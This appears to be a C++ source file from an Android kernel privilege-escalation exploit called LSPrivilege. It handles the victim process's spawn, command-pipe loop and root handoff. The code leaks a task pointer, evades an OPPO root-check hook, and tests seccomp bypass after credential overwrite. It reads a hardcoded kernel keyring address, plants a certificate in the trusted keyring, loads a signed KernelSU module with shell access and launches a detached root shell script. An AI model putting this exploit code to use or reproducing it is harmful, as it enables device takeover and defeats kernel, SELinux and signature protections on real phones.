/*
 * LSPrivilege — victim process protocol: spawn, command pipe loop, root handoff.
 *
 * Split out of main.cpp; the statement order and log text are unchanged.
 */

#include "session/victim_process.hpp"

#include "attack/ops.hpp"
#include "support/native_resource.hpp"

#include <array>
#include <poll.h>
#include <sys/mman.h>
#include <sys/wait.h>

/* W4 domain-switch experiment: raw literal markers only; no printf/snprintf/dprintf in the
 * rooted child or wrapper (forked child libc formatting hung before emitting anything). */
static void w4_raw(const char *s, size_t n) { while (n > 0) { ssize_t r = write(STDOUT_FILENO, s, n); if (r <= 0) break; s += r; n -= (size_t)r; } }
#define W4_RAW_LIT(s) w4_raw(s, sizeof(s) - 1)

/* Fixed-width hex formatter for the bpfread_abs absolute-address argument. No libc
 * printf/snprintf in the forked rooted child (its credential mismatch can hang there). */
static void w4_hex(uintptr_t v, char *out) {
    static const char digits[] = "0123456789abcdef";
    out[0] = '0';
    out[1] = 'x';
    for (int i = 0; i < 16; i++)
        out[2 + i] = digits[(v >> (60 - 4 * i)) & 0xfu];
    out[18] = '\0';
}

/* Minimal raw decimal output for rooted-child markers. No libc printf family
 * in the forked child: fmt writes into out and returns length; emit writes
 * straight to stdout (same raw fd as W4_RAW_LIT). */
static size_t w4_fmt_u64(uint64_t v, char *out) {
    char tmp[24];
    size_t n = 0;
    do {
        tmp[n++] = static_cast<char>('0' + (v % 10u));
        v /= 10u;
    } while (v != 0);
    for (size_t i = 0; i < n; i++) out[i] = tmp[n - 1 - i];
    return n;
}

static void w4_raw_u64(uint64_t v) {
    char out[24];
    const size_t n = w4_fmt_u64(v, out);
    w4_raw(out, n);
}

static void w4_raw_i64(int64_t v) {
    if (v < 0) {
        W4_RAW_LIT("-");
        w4_raw_u64(static_cast<uint64_t>(-(v + 1)) + 1ULL);
    } else {
        w4_raw_u64(static_cast<uint64_t>(v));
    }
}

namespace lsprivilege::session::victim {
    /* Bounded verify read: a zombified child (vivo vr.ko tagB) leaves the
     * uid pipe silent forever, and the stock blocking read hangs the run. */
    static int32_t read_verify_timeout(int fd, void *buf, size_t bytes) {
        struct pollfd pfd{};
        pfd.fd = fd;
        pfd.events = POLLIN;
        if (poll(&pfd, 1, 3000) <= 0) return -1;
        return static_cast<int32_t>(read(fd, buf, bytes));
    }
    /* rooted exits kfree the static init_cred (w2 stores it with no
 * get_cred). park forever, oom_score_adj -1000 so lmkd skips us. */
    static void park_child_process_forever(void) {
        support::UniqueFd adj(open("/proc/self/oom_score_adj", O_WRONLY | O_CLOEXEC));
        if (adj.valid()) {
            const char value[] = "-1000";
            (void) write(adj.get(), value, sizeof(value) - 1);
        }
        /* Drop any inherited runlog/adb pipe fds before parking so the driver's
         * shot client sees EOF; the root script is never dispatched (P path). */
        close(STDIN_FILENO);
        close(STDOUT_FILENO);
        close(STDERR_FILENO);
        for (;;) pause();
    }

    /* 4.14 OPPO root guard (oplus_root_check_succ/oplus_root_reboot): the vendor
     * syscall-exit hook kills a task whose uid/euid/fsuid changed while it was
     * inside a syscall.  A victim blocked in read(cmd_read) during the W2 cred
     * swap therefore gets do_group_exit(SIGKILL) on the way out of that read,
     * before it can answer 'C'.  Keep the child in a pure userspace spin on a
     * shared page across the write: once released, every syscall it enters
     * already sees uid 0 at entry, which the hook skips. */
    static volatile uint32_t *g_victim_hold_flag = nullptr;

    static void ensure_hold_flag(void) {
        if (g_victim_hold_flag != nullptr) return;
        void *sh = mmap(nullptr, 4096, PROT_READ | PROT_WRITE,
                        MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh == MAP_FAILED) return;
        memset(sh, 0, 4096);
        g_victim_hold_flag = static_cast<volatile uint32_t *>(sh);
    }

    static void child_main(VictimContext &p) {
        p.task_read.reset();
        p.cmd_write.reset();
        p.uid_read.reset();
        setpgid(0, 0); /* own group; the parent kills the whole tree on timeout */
        fcntl(p.uid_write.get(), F_SETFD, FD_CLOEXEC); /* keep the probe pipe out of the
                                          * root shell / ksud chain */
        prctl(PR_SET_NAME, "ghostleaf_0123456789");
        /* a real leak reproduces, a fluke vote winner does not. w2 writes to
     * this address, so two runs must agree or the leak is discarded. */
        uintptr_t my_task = attack::perf_find_task();
        int32_t leak_agreed = 0;
        for (int32_t i = 0; i < 2 && my_task; i++) {
            uintptr_t again = attack::perf_find_task();
            if (again == my_task) {
                leak_agreed = 1;
                break;
            }
            my_task = again;
        }
        if (!leak_agreed) my_task = 0;
        write(p.task_write.get(), &my_task, sizeof(my_task));
        p.task_write.reset();
        if (!my_task) _exit(1);
        if (g_victim_hold_flag != nullptr) {
            while (__atomic_load_n(g_victim_hold_flag, __ATOMIC_ACQUIRE) == 0) {
                __asm__ volatile("yield" ::: "memory");
            }
        }
        char cmd;
        while (read(p.cmd_read.get(), &cmd, 1) == 1) {
            if (cmd == 'C') {
                uint32_t uid = getuid();
                pr_info("[childdbg-child] C: getuid()=%u\n", uid);
                const ssize_t cw = write(p.uid_write.get(), &uid, sizeof(uid));
                pr_info("[childdbg-child] C: uid write ret=%zd errno=%d\n", cw, errno);
            } else if (cmd == 'F') {
                /* Forked finit_module probe after W3 cleared TIF_SECCOMP and
             * seccomp.mode: mode==2 re-arms TIF_SECCOMP on fork (probe hits the
             * filter); mode==0 lets it run filter-free to a normal errno. Forked
             * so SIGSYS costs only this. */
                uint32_t code = 0xffffffff;
                int32_t probe_pipe[2];
                if (pipe(probe_pipe) == 0) {
                    pid_t probe = fork();
                    if (probe == 0) {
                        close(probe_pipe[0]);
                        /* Forked probe: keep default SIGSYS so the filter kills it. */
                        signal(SIGSYS, SIG_DFL);
                        errno = 0;
                        long r = syscall(__NR_finit_module, 0, 0, 0);
                        uint32_t out = (r == 0) ? 0 : static_cast<uint32_t>errno;
                        ssize_t nw = write(probe_pipe[1], &out, sizeof(out));
                        (void) nw;
                        _exit(0);
                    }
                    close(probe_pipe[1]);
                    int32_t st = 0;
                    if (waitpid(probe, &st, 0) == probe && WIFEXITED(st)) {
                        ssize_t nr = read(probe_pipe[0], &code, sizeof(code));
                        if (nr != static_cast<ssize_t>(sizeof(code))) code = 0xfffffffe;
                    } else {
                        code = 0xfffffffd; /* probe killed by a signal (SIGSYS) */
                    }
                    close(probe_pipe[0]);
                }
                write(p.uid_write.get(), &code, sizeof(code));
            } else if (cmd == 'M') {
                /* Report comm length + first byte to tell which side a leaf=1 write
             * landed: comm "ghostleaf_012345" zeroed at [target] reads len 0, at
             * [target+8] len 8, untouched len 15. */
                std::array < char, 24 > comm{};
                support::UniqueFd cf(open("/proc/self/comm", O_RDONLY | O_CLOEXEC));
                if (cf.valid()) {
                    const ssize_t n = read(cf.get(), comm.data(), comm.size() - 1);
                    (void) n;
                }
                size_t len = strlen(comm.data());
                while (len > 0 && comm[len - 1] == '\n') {
                    comm[len - 1] = 0;
                    len--;
                }
                uint32_t report =
                        (static_cast<uint32_t>(len) << 8) | static_cast<uint32_t>(static_cast<unsigned char>(comm[0]));
                write(p.uid_write.get(), &report, sizeof(report));
            } else if (cmd == 'W') {
                /* Protect the external watcher from LMK while still in the
                 * allow-all window (sent by the parent before B/Q/K/D). Read
                 * .watch.pid, parse a decimal pid, then write -1000 to that
                 * process's oom_score_adj. No fork/exec, no libc printf, and
                 * no uid-pipe ack: a failure never blocks the W5 chain. */
                long long wpid = 0;
                int wperr = 0;
                char pbuf[32] = {};
                const int pfd = open("/data/local/tmp/lspriv/.watch.pid", O_RDONLY | O_CLOEXEC);
                if (pfd < 0) {
                    wperr = errno;
                } else {
                    errno = 0;
                    const ssize_t pn = read(pfd, pbuf, sizeof(pbuf) - 1);
                    wperr = errno;
                    close(pfd);
                    if (pn > 0) {
                        pbuf[pn] = '\0';
                        const char *s = pbuf;
                        while (*s == ' ' || *s == '\t' || *s == '\r' || *s == '\n') s++;
                        bool any = false;
                        long long v = 0;
                        while (*s >= '0' && *s <= '9') {
                            any = true;
                            if (v <= 100000000LL) {
                                v = v * 10 + (*s - '0');
                            } else {
                                v = -1;
                                break;
                            }
                            s++;
                        }
                        while (*s == ' ' || *s == '\t' || *s == '\r' || *s == '\n') s++;
                        if (any && v > 0 && v <= 0x7fffffffLL && *s == '\0') {
                            wpid = v;
                            wperr = 0;
                        } else if (wperr == 0) {
                            wperr = EINVAL;
                        }
                    } else if (pn == 0 && wperr == 0) {
                        wperr = EINVAL;
                    }
                }
                if (wpid <= 0) {
                    W4_RAW_LIT("[W5] protect watcher FAILED pid=0 errno=");
                    w4_raw_i64(wperr);
                    W4_RAW_LIT("\n");
                } else {
                    char wpath[64];
                    size_t wpos = 0;
                    const char p1[] = "/proc/";
                    for (size_t i = 0; i < sizeof(p1) - 1; i++) wpath[wpos++] = p1[i];
                    wpos += w4_fmt_u64(static_cast<uint64_t>(wpid), wpath + wpos);
                    const char p2[] = "/oom_score_adj";
                    for (size_t i = 0; i < sizeof(p2); i++) wpath[wpos++] = p2[i];
                    const int wfd = open(wpath, O_WRONLY | O_CLOEXEC);
                    if (wfd < 0) {
                        const int oerr = errno;
                        W4_RAW_LIT("[W5] protect watcher FAILED pid=");
                        w4_raw_i64(wpid);
                        W4_RAW_LIT(" errno=");
                        w4_raw_i64(oerr);
                        W4_RAW_LIT("\n");
                    } else {
                        errno = 0;
                        const ssize_t wret = write(wfd, "-1000", 5);
                        const int werr = errno;
                        close(wfd);
                        if (wret == 5) {
                            W4_RAW_LIT("[W5] child protected watcher pid=");
                            w4_raw_i64(wpid);
                            W4_RAW_LIT(" ret=");
                            w4_raw_i64(wret);
                            W4_RAW_LIT("\n");
                        } else {
                            W4_RAW_LIT("[W5] protect watcher FAILED pid=");
                            w4_raw_i64(wpid);
                            W4_RAW_LIT(" errno=");
                            w4_raw_i64(werr);
                            W4_RAW_LIT(" ret=");
                            w4_raw_i64(wret);
                            W4_RAW_LIT("\n");
                        }
                    }
                }
            } else if (cmd == 'B') {
                /* W2-rooted child (kernel SID, initialized==0 allow-all): fork a
                 * runner that execs bpfread_abs with the direct-map alias of the
                 * static builtin_trusted_keys symbol. Single-arg bpfread_abs reads
                 * that absolute kernel address and writes READ[0x..]=0x.. to .hval;
                 * the parent polls .hval for H. The original child waitpid()s and
                 * stays on the cmd pipe. */
                W4_RAW_LIT("[W5] child got B; forking bpfread runner\n");
                const uintptr_t btk_static = 0xffffff800b11dec0ULL;
                const uintptr_t btk_alias =
                    lsprivilege::session::g_exploit_session.addresses.data_alias(btk_static);
                const pid_t bw = fork();
                if (bw < 0) {
                    W4_RAW_LIT("[W5] fork bpfread runner FAILED\n");
                } else if (bw > 0) {
                    int bst = 0;
                    while (waitpid(bw, &bst, 0) < 0 && errno == EINTR) {}
                } else {
                    W4_RAW_LIT("[W5] bpfread runner about to exec (stdout->.hval)\n");
                    const int hfd = open("/data/local/tmp/lspriv/.hval",
                                         O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
                    if (hfd >= 0) {
                        if (dup2(hfd, STDOUT_FILENO) != STDOUT_FILENO) _exit(120);
                        if (hfd != STDOUT_FILENO) close(hfd);
                    }
                    const int efd = open("/data/local/tmp/lspriv/.hval.err",
                                         O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
                    if (efd >= 0) {
                        if (dup2(efd, STDERR_FILENO) != STDERR_FILENO) _exit(121);
                        if (efd != STDERR_FILENO) close(efd);
                    }
                    if (btk_alias == 0) _exit(122);
                    char arg[20];
                    w4_hex(btk_alias, arg);
                    char prog[] = "/data/local/tmp/lspriv/bpfread_abs";
                    char *const argv[] = {prog, arg, nullptr};
                    execv(prog, argv);
                    _exit(127);
                }
            } else if (cmd == 'Q') {
                /* Before W5: the builtin_trusted_keys key still has KEY_USR_VIEW, so
                 * /proc/keys lists its serial. Fork a runner that snapshots that line
                 * to .keys_before; the parent parses the serial and K later passes it
                 * explicitly to keyadd (after W5 clears owner view but sets write). */
                W4_RAW_LIT("[W5] child got Q; forking keys snapshot runner\n");
                const pid_t qw = fork();
                if (qw < 0) {
                    W4_RAW_LIT("[W5] fork keys snapshot runner FAILED\n");
                } else if (qw > 0) {
                    int qst = 0;
                    while (waitpid(qw, &qst, 0) < 0 && errno == EINTR) {}
                } else {
                    static const char kKeysCmd[] =
                        "/system/bin/grep builtin_trusted_keys /proc/keys > /data/local/tmp/lspriv/.keys_before 2>&1";
                    W4_RAW_LIT("[W5] keys snapshot runner about to exec sh -c\n");
                    char shell[] = "/system/bin/sh";
                    char opt[] = "-c";
                    char *const argv[] = {shell, opt, const_cast<char *>(kKeysCmd), nullptr};
                    execv(shell, argv);
                    _exit(127);
                }
            } else if (cmd == 'K') {
                /* Still in the allow-all window: fork a shell runner that performs
                 * keyadd (after W5 granted KEY_USR_WRITE on H+0x90) then insmod of
                 * the signed KernelSU module, writing .keyadd.log/.insmod.log and
                 * .ksu_ready (1 iff /proc/modules contains kernelsu). */
                W4_RAW_LIT("[W5] child got K; forking keyadd+insmod runner\n");
                const pid_t kw = fork();
                if (kw < 0) {
                    W4_RAW_LIT("[W5] fork keyadd+insmod runner FAILED\n");
                } else if (kw > 0) {
                    int kst = 0;
                    while (waitpid(kw, &kst, 0) < 0 && errno == EINTR) {}
                } else {
                    static const char kInstallCmd[] =
                        "read S < /data/local/tmp/lspriv/.serial; "
                        "/data/local/tmp/lspriv/keyadd \"$S\" ksucert /data/local/tmp/lspriv/test_cert.der > /data/local/tmp/lspriv/.keyadd.log 2>&1; "
                        "/system/bin/insmod /data/local/tmp/lspriv/kernelsu22v-signed.ko allow_shell=1 > /data/local/tmp/lspriv/.insmod.log 2>&1; "
                        "if /system/bin/grep -q kernelsu /proc/modules; then echo 1 > /data/local/tmp/lspriv/.ksu_ready; else echo 0 > /data/local/tmp/lspriv/.ksu_ready; fi";
                    W4_RAW_LIT("[W5] keyadd+insmod runner about to exec sh -c\n");
                    char shell[] = "/system/bin/sh";
                    char opt[] = "-c";
                    char *const argv[] = {shell, opt, const_cast<char *>(kInstallCmd), nullptr};
                    execv(shell, argv);
                    _exit(127);
                }
            } else if (cmd == 'D') {
                /* Drop cached inodes before W4. /proc/sys/vm was opened by the parent
                 * before W1 (good label) and inherited here; openat only looks up the
                 * drop_caches leaf through that pinned dirfd (no /proc dir path walk,
                 * no shell/exec). Ack is written to the uid pipe; parent goes straight
                 * to W4 on receipt. */
                uint32_t dack = 0x44455252u; /* "DERR" */
                /* Park-insurance: raise our oom protection while the rooted child is
                 * still in the allow-all window (before W4). Doing this after W4/P
                 * can be denied by SELinux and leaves the parked child killable. */
                const int adj_fd = open("/proc/self/oom_score_adj", O_WRONLY | O_CLOEXEC);
                ssize_t adj_w = -1;
                if (adj_fd >= 0) {
                    adj_w = write(adj_fd, "-1000", 5);
                    close(adj_fd);
                }
                if (adj_w == 5) {
                    W4_RAW_LIT("[W5] child D set oom_score_adj=-1000 before drop\n");
                } else {
                    W4_RAW_LIT("[W5] child D oom_score_adj write FAILED\n");
                }
                const int dfd = p.drop_caches_dir.valid() ? p.drop_caches_dir.get() : -1;
                errno = 0;
                const int cfd = (dfd >= 0) ? openat(dfd, "drop_caches", O_WRONLY | O_CLOEXEC) : -1;
                if (cfd >= 0) {
                    errno = 0;
                    const ssize_t dw = write(cfd, "3", 1);
                    if (dw == 1) dack = 0x44524f50u; /* "DROP" */
                    close(cfd);
                }
                (void) write(p.uid_write.get(), &dack, sizeof(dack));
            } else if (cmd == 'P') {
                /* w2 rooted this task; park */
                p.cmd_read.reset();
                p.uid_write.reset();
                park_child_process_forever();
            } else if (cmd == 'G' || cmd == 'X') {
                pr_info("handoff: root script path=%s\n", (config::runtime_config_snapshot().root_script_path.c_str()));
                break;
            }
        }
        pr_info("[childdbg-child] cmd loop ended; getuid()=%u\n", getuid());
        p.cmd_read.reset();
        if (getuid() != 0) {
            p.uid_write.reset();
            _exit(1);
        }
        /* Don't leak app-side fds into the root shell chain: ksud/zygisk
     * daemons must not keep their write ends open. */
        /* Every live descriptor above stdio must not leak into the exec chain,
         * however high the soft limit goes; the old 1024 cutoff missed the
         * descriptors the spray opens past it. */
        int32_t fd_limit = 1024;
        struct rlimit nofile_limit{};
        if (getrlimit(RLIMIT_NOFILE, &nofile_limit) == 0 &&
            nofile_limit.rlim_cur != RLIM_INFINITY &&
            nofile_limit.rlim_cur <= static_cast<rlim_t>(1048576)) {
            fd_limit = static_cast<int32_t>(nofile_limit.rlim_cur);
        }
        for (int32_t fd = 3; fd < fd_limit; fd++) {
            int32_t fl = fcntl(fd, F_GETFD);
            if (fl >= 0) fcntl(fd, F_SETFD, fl | FD_CLOEXEC);
        }
        /* Pin the path in a stack buffer before fork/exec. The RuntimeConfig path
     * is now std::string-owned; passing its heap pointer straight into execl()
     * failed with EFAULT at the kernel boundary even though userspace could
     * print it, so the exec path must travel in process-stable stack storage. */
        std::array < char, 320 > script_path{};
        snprintf(script_path.data(), script_path.size(), "%s",
                 config::runtime_config_snapshot().root_script_path.c_str());
        pid_t worker = fork();
        if (worker == 0) {
            /* Detach into a brand-new session: the independent root shell owns the
         * whole chain (ksud late-load + module watch) and must survive the
         * exploit parent killing this group on timeout. */
            if (setsid() < 0) _exit(1);
            errno = 0;
            support::UniqueFd probe(open(script_path.data(), O_RDONLY | O_CLOEXEC));
            pr_info("handoff: script open fd=%d errno=%d path=%s\n", probe.get(), errno,
                    script_path.data());
            execl("/system/bin/sh", "sh", script_path.data(),
                  static_cast<char *>(nullptr));
            pr_warning("execl root script failed path=%s errno=%d\n",
                       script_path.data(), errno);
            _exit(1);
        }
        pr_info("handoff: root shell worker pid=%d\n", worker);
        if (worker < 0) {
            pr_warning("fork() for root shell failed errno=%d; parking rooted child\n", errno);
            p.uid_write.reset();
            park_child_process_forever();
        }
        /* the worker holds a fresh cred copy; this task holds the raw init_cred */
        p.uid_write.reset();
        park_child_process_forever();
    }

    /* The victim is forked while the parent still holds the heap-spray socket
     * pairs from the previous prepare (hundreds of AF_UNIX pairs full of
     * skbs).  They are not CLOEXEC and a plain fork() copies them into the
     * victim, so closing them in the parent later would not release the
     * queued skbs: the next prepare (W2) would exhaust memory and the OOM
     * killer finds only oom_score_adj -1000 tasks -> kernel panic.  Keep only
     * the protocol pipes in the child. */
    static void close_extra_fds_keep_pipes(const VictimContext &p) noexcept {
        const int32_t keep[7] = {p.task_read.get(), p.task_write.get(), p.cmd_read.get(),
                                 p.cmd_write.get(), p.uid_read.get(), p.uid_write.get(),
                                 p.drop_caches_dir.get()};
        long limit = 65536;
        struct rlimit rl{};
        if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_cur != RLIM_INFINITY &&
            rl.rlim_cur > 0 && rl.rlim_cur < static_cast<rlim_t>(limit)) {
            limit = static_cast<long>(rl.rlim_cur);
        }
        for (long fd = 3; fd < limit; fd++) {
            bool is_keep = false;
            for (int i = 0; i < 7; i++) {
                if (keep[i] == static_cast<int32_t>(fd)) {
                    is_keep = true;
                    break;
                }
            }
            if (!is_keep) {
                (void) close(static_cast<int>(fd));
            }
        }
    }

    static pid_t spawn_child(VictimContext &p) {
        ensure_hold_flag();
        if (g_victim_hold_flag != nullptr) {
            __atomic_store_n(g_victim_hold_flag, 0u, __ATOMIC_RELEASE);
        }
        std::array<int32_t, 2> p1{}, p2{}, p3{};
        if (pipe(p1.data()) < 0 || pipe(p2.data()) < 0 || pipe(p3.data()) < 0) return -1;
        p.task_read.reset(p1[0]);
        p.task_write.reset(p1[1]);
        p.cmd_read.reset(p2[0]);
        p.cmd_write.reset(p2[1]);
        p.uid_read.reset(p3[0]);
        p.uid_write.reset(p3[1]);
        pid_t child = fork();
        if (child < 0) return -1;
        if (child == 0) {
            close_extra_fds_keep_pipes(p);
            child_main(p);
            _exit(1);
        }
        p.task_write.reset();
        p.cmd_read.reset();
        p.uid_write.reset();
        p.set_child(child);
        return child;
    }

    /* Fork the victim and read back the task pointer perf leaked. */
    std::optional<VictimSpawn> spawn_victim(VictimContext &p) {
        pid_t child = spawn_child(p);
        if (child < 0) return std::nullopt;
        uintptr_t task = 0;
        ssize_t nr = read(p.task_read.get(), &task, sizeof(task));
        p.task_read.reset();
        const uintptr_t leaked = (nr == static_cast<ssize_t>(sizeof(task)))
                                     ? task
                                     : 0;
        return VictimSpawn{child, leaked};
    }

    int32_t verify_selinux_stage(void *context) {
        (void) context;
        if (!attack::check_selinux_off()) return 0;
        pr_success("SELinux permissive\n");
        return 1;
    }

    /* Diagnostic (4.14 W2 bring-up): show the victim's /proc state around the
     * credential write.  Uid reflects cred->uid, so after a successful W2
     * write (+repair) this reads "0 0 0 0" while the child is still alive. */
    void log_child_proc_state(const VictimContext &p, const char *when) {
        const pid_t pid = p.child();
        if (pid <= 0) {
            pr_info("[childdbg] %s: child pid=%d\n", when, static_cast<int>(pid));
            return;
        }
        char path[64];
        snprintf(path, sizeof(path), "/proc/%d/status", static_cast<int>(pid));
        FILE *f = fopen(path, "r");
        if (f == nullptr) {
            pr_warning("[childdbg] %s pid=%d: /proc/%d/status unreadable errno=%d\n", when,
                       static_cast<int>(pid), static_cast<int>(pid), errno);
            return;
        }
        char line[256];
        char name[64] = "?";
        char state[64] = "?";
        char uid[128] = "?";
        char gid[128] = "?";
        while (fgets(line, sizeof(line), f) != nullptr) {
            if (strncmp(line, "Name:", 5) == 0) {
                (void) sscanf(line, "Name:\t%63[^\n]", name);
            } else if (strncmp(line, "State:", 6) == 0) {
                (void) sscanf(line, "State:\t%63[^\n]", state);
            } else if (strncmp(line, "Uid:", 4) == 0) {
                (void) sscanf(line, "Uid:\t%127[^\n]", uid);
            } else if (strncmp(line, "Gid:", 4) == 0) {
                (void) sscanf(line, "Gid:\t%127[^\n]", gid);
            }
        }
        fclose(f);
        pr_info("[childdbg] %s pid=%d Name=%s State=%s Uid=%s Gid=%s\n", when,
                static_cast<int>(pid), name, state, uid, gid);
    }

    int32_t verify_w2_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        log_child_proc_state(stage->pipes, "before-C");
        if (g_victim_hold_flag != nullptr) {
            __atomic_store_n(g_victim_hold_flag, 1u, __ATOMIC_RELEASE);
        }
        if (write(stage->pipes.cmd_write.get(), "C", 1) != 1) return 0;

        uint32_t child_uid = 9999;
        if (read_verify_timeout(stage->pipes.uid_read.get(), &child_uid,
                                sizeof(child_uid)) !=
            static_cast<ssize_t>(sizeof(child_uid))) {
            pr_warning("child uid read timed out (3s); child silent\n");
            log_child_proc_state(stage->pipes, "after-timeout");
            {
                /* Diagnostic: did the child exit by itself or die from a signal? */
                int dbg_status = 0;
                const pid_t dbg_wr = waitpid(stage->pipes.child(), &dbg_status, WNOHANG);
                if (dbg_wr == stage->pipes.child()) {
                    if (WIFSIGNALED(dbg_status)) {
                        pr_info("[childdbg] waitpid: child killed by signal %d\n",
                                WTERMSIG(dbg_status));
                    } else {
                        pr_info("[childdbg] waitpid: child exited code=%d\n",
                                WIFEXITED(dbg_status) ? WEXITSTATUS(dbg_status) : -1);
                    }
                } else {
                    pr_info("[childdbg] waitpid WNOHANG ret=%d errno=%d\n",
                            static_cast<int>(dbg_wr), errno);
                }
            }
            return 0;
        }
        pr_info("child uid = %u\n", child_uid);
        if (child_uid != 0) return 0;
        pr_success("child is root!\n");
        return 1;
    }

    int32_t verify_seccomp_probe_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "F", 1) != 1) return 0;

        uint32_t code = 0;
        if (read_verify_timeout(stage->pipes.uid_read.get(), &code, sizeof(code)) !=
            static_cast<ssize_t>(sizeof(code))) {
            pr_warning("seccomp probe read timed out (3s)\n");
            return 0;
        }
        pr_info("seccomp finit_module probe = 0x%x\n", code);
        /* SIGSYS (0xfffffffd) = filter kills; EPERM/ENOSYS = its RET_ERRNO actions.
     * With init_cred + permissive SELinux a real probe fails with a normal
     * errno instead. */
        if (code == 0xfffffffd || code == 0xfffffffe || code == 0xffffffff ||
            code == 1 || code == 38) {
            return 0;
        }
        pr_success("child seccomp filter bypassed (finit_module errno=%u)\n", code);
        return 1;
    }

    int32_t verify_leaf_dir_stage(void *context) {
        auto *stage = static_cast<struct w3_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "M", 1) != 1) return 0;

        uint32_t report = 0;
        if (read_verify_timeout(stage->pipes.uid_read.get(), &report, sizeof(report)) !=
            static_cast<ssize_t>(sizeof(report))) {
            pr_warning("leaf dir probe read timed out (3s)\n");
            return 0;
        }
        size_t len = (report >> 8) & 0xff;
        unsigned char c0 = static_cast<unsigned char>(report & 0xff);
        pr_info("leaf dir probe comm_len=%u comm[0]=%02x\n", (unsigned) len, c0);
        if (len == 8) {
            stage->leaf_to_target8 = 1;
            pr_info("leaf=1 write lands on [target+8]\n");
            return 1;
        }
        if (len == 0) {
            stage->leaf_to_target8 = 0;
            pr_info("leaf=1 write lands on [target]\n");
            return 1;
        }
        if (len == 15) {
            pr_warning("leaf dir probe: comm untouched (write missed the comm field)\n");
            return 0;
        }
        pr_warning("leaf dir probe ambiguous (len=%u c0=%02x)\n", (unsigned) len, c0);
        return 0;
    }
} // namespace lsprivilege::session::victim
